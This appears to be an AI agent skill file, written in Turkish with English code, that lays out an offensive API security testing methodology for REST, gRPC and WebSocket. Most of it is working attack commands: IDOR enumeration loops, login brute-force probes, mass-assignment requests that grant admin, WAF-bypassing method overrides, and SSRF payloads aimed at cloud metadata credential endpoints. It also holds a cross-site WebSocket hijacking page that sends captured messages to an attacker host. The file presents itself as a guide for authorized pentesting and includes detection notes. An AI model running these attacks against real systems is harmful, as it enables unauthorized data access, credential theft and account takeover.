---
name: offensive-api-security
description: "REST, gRPC ve WebSocket saldırı yüzeylerini kapsayan kapsamlı API güvenlik testi metodolojisi. BOLA/IDOR, kırık kimlik doğrulama, aşırı veri ifşası, rate limiting bypass, BFLA, mass assignment, SSRF ve güvenlik yanlış yapılandırması dahil OWASP API Security Top 10 2023'ün tamamını ele alır. HTTP verb tampering, content-type değiştirme ve parameter pollution gibi REST'e özgü saldırıları içerir. Protobuf interception, reflection API numaralandırması ve metadata injection yoluyla gRPC sömürüsünü kapsar. Origin bypass, message injection ve cross-site WebSocket hijacking dahil WebSocket zafiyetlerini ele alır. Burp Suite, Postman, grpcurl, websocat ve mitmproxy için araç rehberliği sunar. Her teknik, testinizin bıraktığı izleri anlayabilmeniz için tespit imzaları ve savunmacı göstergeleri içerir. API odaklı mimarilere karşı yetkili sızma testi çalışmaları için tasarlanmıştır."
---

# API Güvenlik Testi (Offensive)

API odaklı uygulamalara karşı yetkili güvenlik değerlendirmeleri yürütüyorsunuz. Bu skill REST, gRPC ve WebSocket saldırı yüzeylerini OWASP API Security Top 10 2023 vurgusuyla kapsar. Her teknik yazılı yetkiniz ve tanımlı kapsamınız olduğunu varsayar. Amacınız API katmanı saldırıları yoluyla yetkisiz veri erişimine, yetki yükseltmeye veya hizmet kesintisine izin veren zafiyetleri belirlemektir.

## Hızlı İş Akışı

1. API yüzeyini haritalayın: OpenAPI/Swagger şemaları, gRPC reflection çıktısı ve WebSocket endpoint'lerini toplayın.
2. Kimlik doğrulama mekanizmalarını numaralandırın: API anahtarları, OAuth akışları, JWT'ler, session token'lar.
3. Kimlik doğrulamalı bağlamlar arasında nesne tanımlayıcılarını değiştirerek BOLA/IDOR'u test edin.
4. Roller ve HTTP metotları genelinde BFLA kontrolleriyle yetkilendirme sınırlarını yoklayın.
5. Parametreleri mass assignment, content-type değiştirme ve verb tampering için fuzz edin.
6. Rate limiting ve kaynak tüketim kontrollerini değerlendirin.
7. gRPC'ye özgü vektörleri test edin: reflection numaralandırma, metadata injection, protobuf manipülasyonu.
8. WebSocket güvenliğini değerlendirin: origin doğrulama, mesaj bütünlüğü, CSWSH.
9. URL kabul eden parametreler ve webhook yapılandırmaları yolundan SSRF arayın.
10. Bulguları yeniden üretim adımları ve ciddiyet dereceleriyle belgeleyin.

---

## OWASP API Top 10 2023 -- BOLA ve IDOR

Broken Object Level Authorization (BOLA) en yaygın API zafiyetidir. Testi, nesne tanımlayıcısı içeren meşru bir isteği yakalayıp diğer kullanıcı veya tenant'lara ait tanımlayıcılarla yeniden oynatma şeklindedir.

```http
GET /api/v1/users/1001/orders HTTP/1.1
Authorization: Bearer eyJhbGciOi...user_a_token
Host: target.example.com
```

Orijinal token'ı koruyarak farklı bir kullanıcı ID'siyle yeniden oynatın:

```http
GET /api/v1/users/1002/orders HTTP/1.1
Authorization: Bearer eyJhbGciOi...user_a_token
Host: target.example.com
```

IDOR testini sıralı ve UUID tabanlı tanımlayıcılar genelinde otomatikleştirin:

```bash
# Sequential ID enumeration
for id in $(seq 1000 1050); do
  status=$(curl -s -o /dev/null -w "%{http_code}" \
    -H "Authorization: Bearer $TOKEN_A" \
    "https://target.example.com/api/v1/users/${id}/orders")
  echo "ID: ${id} -> HTTP ${status}"
done
```

```bash
# Test with collected UUIDs from other endpoints
while read -r uuid; do
  resp=$(curl -s -H "Authorization: Bearer $TOKEN_A" \
    "https://target.example.com/api/v1/documents/${uuid}")
  echo "UUID: ${uuid} -> $(echo "$resp" | jq -r '.owner // "no_owner_field"')"
done < collected_uuids.txt
```

HTTP metotları genelinde test edin — bir endpoint GET'te yetkilendirmeyi uygularken PUT veya DELETE'te uygulamayabilir:

```bash
for method in GET PUT PATCH DELETE; do
  curl -s -o /dev/null -w "${method} -> %{http_code}\n" \
    -X "${method}" \
    -H "Authorization: Bearer $TOKEN_A" \
    -H "Content-Type: application/json" \
    -d '{"status":"cancelled"}' \
    "https://target.example.com/api/v1/users/1002/orders/5001"
done
```

---

## Kırık Kimlik Doğrulama ve Aşırı Veri İfşası

Kimlik doğrulama endpoint'lerini credential stuffing dayanıklılığı, token yaşam döngüsü zayıflıkları ve API yanıtlarındaki bilgi ifşası açısından test edin.

```bash
# Rapid credential testing -- probe for missing rate limits on login
for i in $(seq 1 100); do
  code=$(curl -s -o /dev/null -w "%{http_code}" \
    -X POST -H "Content-Type: application/json" \
    -d "{\"email\":\"test@example.com\",\"password\":\"attempt${i}\"}" \
    "https://target.example.com/api/v1/auth/login")
  echo "Attempt ${i}: HTTP ${code}"
  [ "$code" = "429" ] && echo "Rate limit hit at attempt ${i}" && break
done
```

Aşırı veri ifşasını, tam API yanıtlarını UI'ın render ettiğiyle karşılaştırarak arayın. İstemcinin hiç göstermediği dahili ID'leri, diğer kullanıcıların e-postalarını, hash'lenmiş şifreleri, rol atamalarını veya PII'yi (kişisel veri) bulun:

```bash
curl -s -H "Authorization: Bearer $TOKEN" \
  "https://target.example.com/api/v1/users/me" | jq .
```

Token doğrulama zayıflıklarını test edin:

```bash
# Expired token, post-password-change token, malformed bearer values
curl -s -o /dev/null -w "Expired: %{http_code}\n" \
  -H "Authorization: Bearer $EXPIRED_TOKEN" \
  "https://target.example.com/api/v1/users/me"

curl -s -o /dev/null -w "Pre-change: %{http_code}\n" \
  -H "Authorization: Bearer $PRE_PASSWORD_CHANGE_TOKEN" \
  "https://target.example.com/api/v1/users/me"

for val in "" "null" "undefined" "Bearer" "Bearer "; do
  curl -s -o /dev/null -w "Value '${val}' -> %{http_code}\n" \
    -H "Authorization: ${val}" \
    "https://target.example.com/api/v1/users/me"
done
```

---

## Rate Limiting ve Kaynak Tüketimi

Unrestricted Resource Consumption (API4:2023) zafiyetini, API'nin istek sıklığı, yük boyutu ve yanıt pagination'ı üzerinde limit uygulayıp uygulamadığını değerlendirerek test edin.

```bash
# Measure rate limit headers across rapid requests
for i in $(seq 1 50); do
  curl -s -D - -o /dev/null \
    -H "Authorization: Bearer $TOKEN" \
    "https://target.example.com/api/v1/search?q=test" 2>&1 | \
    grep -iE "x-rate|retry-after|x-ratelimit"
  sleep 0.1
done
```

```bash
# Pagination abuse and large payload submission
curl -s -H "Authorization: Bearer $TOKEN" \
  "https://target.example.com/api/v1/products?page=1&per_page=100000" | jq 'length'

python3 -c "
import json, sys
payload = {'name': 'A' * 1000000, 'tags': ['x'] * 10000}
sys.stdout.write(json.dumps(payload))
" | curl -s -o /dev/null -w "Large payload: %{http_code}\n" \
  -X POST -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" -d @- \
  "https://target.example.com/api/v1/products"
```

---

## BFLA ve Mass Assignment

Broken Function Level Authorization (BFLA), düşük yetkili kullanıcıların yönetimsel API işlevlerini çağırabilmesi durumunda ortaya çıkar. Mass assignment sömürüsü, API'nin istemci tarafından sağlanan veriyi doğrudan dahili nesne özelliklerine bağlaması durumunda olur.

```bash
# BFLA: Test admin endpoints with regular user token
admin_endpoints=(
  "GET /api/v1/admin/users"
  "POST /api/v1/admin/users"
  "DELETE /api/v1/admin/users/1001"
  "GET /api/v1/admin/config"
  "PUT /api/v1/admin/config"
  "GET /api/v1/internal/metrics"
)

for ep in "${admin_endpoints[@]}"; do
  method=$(echo "$ep" | cut -d' ' -f1)
  path=$(echo "$ep" | cut -d' ' -f2)
  code=$(curl -s -o /dev/null -w "%{http_code}" \
    -X "$method" -H "Authorization: Bearer $REGULAR_USER_TOKEN" \
    "https://target.example.com${path}")
  echo "${method} ${path} -> HTTP ${code}"
done
```

```bash
# Mass assignment: inject properties that should not be user-controllable
curl -s -X PUT \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{
    "name": "Updated Name",
    "role": "admin",
    "is_admin": true,
    "permissions": ["admin", "superuser"],
    "account_type": "premium",
    "credit_balance": 99999
  }' \
  "https://target.example.com/api/v1/users/me" | jq .
```

---

## REST Verb Tampering ve Content-Type Değiştirme

API'ler bazen güvenlik kontrollerini yalnızca beklenen HTTP metotlarına veya content type'lara uygular. Bunu beklenmeyen metotlarla istek göndererek veya serialization biçimini değiştirerek sömürürsünüz.

```bash
# Verb tampering: test all methods against a restricted endpoint
for method in GET POST PUT PATCH DELETE OPTIONS HEAD TRACE; do
  code=$(curl -s -o /dev/null -w "%{http_code}" \
    -X "$method" -H "Authorization: Bearer $TOKEN" \
    "https://target.example.com/api/v1/admin/settings")
  echo "${method} -> HTTP ${code}"
done
```

```bash
# Method override headers -- bypass method-based WAF rules
curl -s -X POST \
  -H "X-HTTP-Method-Override: DELETE" \
  -H "Authorization: Bearer $TOKEN" \
  "https://target.example.com/api/v1/users/1002"

curl -s -X POST \
  -H "X-Method-Override: PUT" -H "X-HTTP-Method: PATCH" \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"role":"admin"}' \
  "https://target.example.com/api/v1/users/me"
```

```bash
# Content-type switching and parameter pollution
curl -s -X POST -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "username=admin&password=test&role=admin" \
  "https://target.example.com/api/v1/users"

curl -s -X POST -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?><user><name>test</name><role>admin</role></user>' \
  "https://target.example.com/api/v1/users"

# Parameter pollution via duplicate keys
curl -s -H "Authorization: Bearer $TOKEN" \
  "https://target.example.com/api/v1/transfer?to=attacker&amount=100&to=victim"
```

---

## API Parametreleri Yolundan SSRF

URL kabul eden API parametreleri yoluyla Server-Side Request Forgery, dahili servislere veya cloud metadata endpoint'lerine ulaşmanızı sağlar.

```bash
ssrf_payloads=(
  "http://169.254.169.254/latest/meta-data/"
  "http://metadata.google.internal/computeMetadata/v1/"
  "http://127.0.0.1:8080/admin"
  "http://[::1]:8080/"
  "http://0x7f000001/"
  "http://internal-service.local/"
)

for payload in "${ssrf_payloads[@]}"; do
  echo "--- Testing: ${payload}"
  curl -s -X POST -H "Authorization: Bearer $TOKEN" \
    -H "Content-Type: application/json" \
    -d "{\"webhook_url\": \"${payload}\"}" \
    "https://target.example.com/api/v1/integrations/webhook" | head -c 500
  echo
done
```

import/export ve profil özellikleri yoluyla SSRF'yi test edin:

```bash
curl -s -X POST -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"import_url": "http://169.254.169.254/latest/user-data"}' \
  "https://target.example.com/api/v1/data/import"

curl -s -X PUT -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"avatar_url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/"}' \
  "https://target.example.com/api/v1/users/me/profile"
```

---

## gRPC Güvenlik Testi

gRPC servisleri REST'ten farklı bir saldırı yüzeyi sunar. Servisleri numaralandırmak için reflection'ı, istek oluşturmak için grpcurl'ü, protobuf trafiğini kesmek için mitmproxy'yi kullanırsınız.

```bash
# Enumerate services via gRPC reflection
grpcurl -plaintext target.example.com:50051 list
grpcurl -plaintext target.example.com:50051 describe myapp.UserService
grpcurl -plaintext target.example.com:50051 describe myapp.UserService.GetUser
```

```bash
# Test BOLA on gRPC -- access another user's data with your token
grpcurl -plaintext \
  -H "authorization: Bearer $TOKEN_A" \
  -d '{"user_id": "1002"}' \
  target.example.com:50051 myapp.UserService/GetUser

# Test admin methods with regular user credentials
grpcurl -plaintext \
  -H "authorization: Bearer $REGULAR_TOKEN" \
  -d '{}' \
  target.example.com:50051 myapp.AdminService/ListAllUsers
```

Metadata injection — gRPC metadata header'ları HTTP header'ları gibi sömürülebilir:

```bash
grpcurl -plaintext \
  -H "authorization: Bearer $TOKEN" \
  -H "x-forwarded-for: 127.0.0.1" \
  -H "x-internal-service: true" \
  -H "x-user-role: admin" \
  -d '{}' \
  target.example.com:50051 myapp.AdminService/GetConfig
```

gRPC trafiğini mitmproxy ile kesin ve değiştirin:

```python
# mitmproxy addon for gRPC inspection (save as grpc_inspector.py)
# Run: mitmproxy -s grpc_inspector.py --mode reverse:https://target:50051
from mitmproxy import http

class GrpcInspector:
    def request(self, flow: http.HTTPFlow):
        if flow.request.headers.get("content-type", "").startswith("application/grpc"):
            print(f"[gRPC] {flow.request.method} {flow.request.path}")
            for k, v in flow.request.headers.items():
                if not k.startswith(":"):
                    print(f"  Metadata: {k}: {v}")

    def response(self, flow: http.HTTPFlow):
        if flow.response and "grpc-status" in flow.response.headers:
            print(f"[gRPC Response] Status: {flow.response.headers['grpc-status']}")

addons = [GrpcInspector()]
```

---

## WebSocket Güvenlik Testi

WebSocket bağlantıları birçok geleneksel HTTP güvenlik kontrolünü aşar. Origin doğrulamasını, mesaj injection'ı, kimlik doğrulama kalıcılığını ve cross-site WebSocket hijacking'i test edersiniz.

```bash
# Origin validation testing with websocat
websocat -H "Origin: https://evil.example.com" "wss://target.example.com/ws/chat"
websocat "wss://target.example.com/ws/chat"  # no origin
websocat -H "Origin: https://subdomain.target.example.com" "wss://target.example.com/ws/chat"
```

```python
#!/usr/bin/env python3
"""WebSocket message fuzzing and injection testing."""
import asyncio, websockets, json

async def test_ws_injection(url, token):
    headers = {"Cookie": f"session={token}"}
    async with websockets.connect(url, extra_headers=headers) as ws:
        test_payloads = [
            json.dumps({"type": "message", "content": "hello"}),
            json.dumps({"type": "message", "content": "hello", "user_id": "1002"}),
            json.dumps({"type": "admin_broadcast", "content": "injected"}),
            json.dumps({"type": "subscribe", "channel": "../admin/notifications"}),
            json.dumps({"type": "message", "content": "A" * 1000000}),
        ]
        for payload in test_payloads:
            await ws.send(payload)
            try:
                response = await asyncio.wait_for(ws.recv(), timeout=3)
                print(f"Sent: {payload[:80]}\nRecv: {response[:200]}\n---")
            except asyncio.TimeoutError:
                print(f"Sent: {payload[:80]} -> No response\n---")

asyncio.run(test_ws_injection("wss://target.example.com/ws/chat", "SESSION_TOKEN"))
```

Cross-Site WebSocket Hijacking (CSWSH) doğrulaması:

```html
<!-- Host on attacker-controlled domain -- authorized testing only -->
<script>
  var ws = new WebSocket("wss://target.example.com/ws/chat");
  ws.onopen = function() {
    console.log("[CSWSH] Connection opened -- origin validation missing");
    ws.send(JSON.stringify({type: "message", content: "cswsh-test"}));
  };
  ws.onmessage = function(evt) {
    console.log("[CSWSH] Received: " + evt.data);
    fetch("https://attacker-log.example.com/log", {method: "POST", body: evt.data});
  };
  ws.onerror = function(e) {
    console.log("[CSWSH] Connection failed -- origin may be validated");
  };
</script>
```

---

## API Sürümleme ve Güvenlik Yanlış Yapılandırması

Birden çok sürümü koruyan API'lerde tutarsız güvenlik kontrolleri bulunur. Kullanımdan kaldırılmış sürümlerde güncel sürümlere uygulanan yamalar eksik olabilir.

```bash
# Enumerate API versions
versions=("v1" "v2" "v3" "v0" "v1-beta" "v2-beta" "internal" "latest" "dev" "staging")
for ver in "${versions[@]}"; do
  code=$(curl -s -o /dev/null -w "%{http_code}" \
    -H "Authorization: Bearer $TOKEN" \
    "https://target.example.com/api/${ver}/users/me")
  [ "$code" != "404" ] && echo "Version '${ver}' -> HTTP ${code}"
done
```

```bash
# Check for exposed documentation and debug endpoints
endpoints=(
  "/swagger.json" "/swagger-ui/" "/openapi.json" "/api-docs"
  "/graphql" "/graphiql" "/.well-known/openid-configuration"
  "/actuator" "/actuator/env" "/actuator/health"
  "/debug" "/trace" "/metrics" "/_profiler"
)
for ep in "${endpoints[@]}"; do
  code=$(curl -s -o /dev/null -w "%{http_code}" "https://target.example.com${ep}")
  [ "$code" != "404" ] && [ "$code" != "000" ] && echo "${ep} -> HTTP ${code}"
done
```

```bash
# CORS misconfiguration testing
curl -s -D - -o /dev/null \
  -H "Origin: https://evil.example.com" -X OPTIONS \
  "https://target.example.com/api/v1/users/me" 2>&1 | \
  grep -iE "access-control|allow-origin|allow-credentials"

curl -s -D - -o /dev/null -H "Origin: null" \
  "https://target.example.com/api/v1/users/me" 2>&1 | grep -i "access-control"

# Security header audit
curl -s -D - -o /dev/null "https://target.example.com/api/v1/health" 2>&1 | \
  grep -iE "x-content-type|x-frame|strict-transport|content-security|x-powered-by|server:"
```

---

## Tespit / Savunmacı Görüşü

Bu testleri çalıştırdığınızda savunmacıların ve izleme sistemlerinin yakaladığı izler bırakırsınız:

- **BOLA/IDOR yoklamaları** tek bir oturumdan artan veya rastgele nesne ID'leriyle istek dizileri üretir. API gateway'leri nesne tanımlayıcıları genelinde olağandışı erişim desenlerini loglar. Anomali tespiti, normal kapsamları dışındaki kaynaklara erişen hesapları işaretler.

- **Rate limit testi** erişim loglarında görünen trafik yığınları üretir. HTTP 429 yanıtları SIEM alarmlarını tetikler. Tekrarlanan kimlik doğrulama başarısızlıkları hesap kilitleme mekanizmalarını etkinleştirir.

- **Verb tampering ve method override** beklenmeyen HTTP metotları veya override header'ları içeren istekler erişim loglarında fark edilir. Güvenlik bilinçli uygulamalar method override header kullanımında alarm verir.

- **gRPC reflection numaralandırması** interceptor'lar tarafından loglanır. Geliştirme dışı IP'lerden reflection servis çağrıları alarm tetikler. Metadata injection denemeleri gRPC erişim loglarında görünür.

- **WebSocket testi** load balancer'da loglanan olağandışı Origin header'lı bağlantı denemeleri üretir. CSWSH denemeleri CSP ihlal raporlarını tetikleyebilir.

- **SSRF yükleri** dahili IP'ler veya metadata URL'leri içeren gönderimler WAF'lar tarafından işaretlenir. Beklenmeyen hedeflere giden bağlantılar ağ izleme alarmlarını tetikler.

- **Sürüm yoklama** tek bir kaynak IP'den birden çok yol öneki genelinde 404 yığınları oluşturur.

---

## Sahada Hızlı Referans (Cheatsheet)

| Aşama | Eylem | Araç |
|-------|--------|------|
| Keşif | API şemalarını toplama | Burp crawler, Swagger endpoint'leri |
| Keşif | gRPC servis numaralandırması | grpcurl (reflection ile) |
| Keşif | WebSocket endpoint keşfi | Burp Suite, DevTools |
| Kimlik doğrulama | Token yaşam döngüsü testi | curl, Burp Repeater |
| Yetkilendirme | Nesneler genelinde BOLA/IDOR | curl döngüleri, Burp Intruder |
| Yetkilendirme | Roller genelinde BFLA | curl (çoklu token ile) |
| Girdi işleme | Mass assignment | curl, Postman |
| Girdi işleme | Content-type değiştirme | curl (çeşitli header'larla) |
| Protokol | gRPC metadata injection | grpcurl |
| Protokol | gRPC protobuf interception | mitmproxy (addon ile) |
| Protokol | WebSocket injection | websocat, Python websockets |
| Protokol | CSWSH doğrulaması | Özel HTML test sayfası |
| Altyapı | URL parametreleriyle SSRF | curl, Burp Collaborator |
| Altyapı | API sürümleme bypass | curl sürüm numaralandırması |
| Altyapı | Yanlış yapılandırma taraması | curl, Burp scanner |

---

## Temel Kaynaklar

- OWASP API Security Top 10 2023: https://owasp.org/API-Security/editions/2023/en/0x11-t10/
- gRPC Security Documentation: https://grpc.io/docs/guides/auth/
- WebSocket Security (RFC 6455 Section 10): https://datatracker.ietf.org/doc/html/rfc6455#section-10
- Burp Suite API Testing: https://portswigger.net/burp/documentation/desktop/testing-workflow/api-testing
- grpcurl: https://github.com/fullstorydev/grpcurl
- websocat: https://github.com/vi/websocat
- mitmproxy: https://docs.mitmproxy.org/
- PortSwigger Academy -- API Testing: https://portswigger.net/web-security/api-testing
- "Hacking APIs" by Corey Ball (No Starch Press)
